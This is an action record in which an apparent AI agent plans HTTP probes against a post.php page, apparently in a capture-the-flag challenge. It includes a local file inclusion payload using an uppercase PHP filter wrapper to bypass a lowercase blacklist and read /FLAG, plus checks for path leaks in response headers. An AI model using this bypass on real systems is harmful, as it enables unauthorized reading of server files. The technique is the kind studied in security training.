# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: POST到post.php携带id参数+大写协议绕过+检查响应头路径泄露

## Params

```json
{"@action":"tool_compose","human_readable_thought":"POST到post.php携带id参数+大写协议绕过+检查响应头路径泄露","identifier":"source_code_and_post_test","next_movements":[{"content":"通过非常规向量探索源码读取路径与隐藏包含入口","id":"deep_source_probe","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"post_id_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST到post.php，在请求体中携带id=ScriptKiddie.php，测试是否走不同代码分支(若POST body中的id被include则响应应为文章内容)\",\"depends_on\":[]},{\"call_id\":\"uppercase_php_wrapper\",\"tool_name\":\"do_http_request\",\"call_intent\":\"测试id=PHP://filter/convert.base64-encode/resource=/FLAG (大写PHP协议名)，PHP流包装器协议名大小写不敏感但黑名单可能仅检查小写\",\"depends_on\":[]},{\"call_id\":\"check_headers_path\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /post.php?id=ScriptKiddie.php 并show-request=yes，检查所有响应头是否泄露文件路径(如X-Powered-By、Location等)\",\"depends_on\":[]}]"}
```

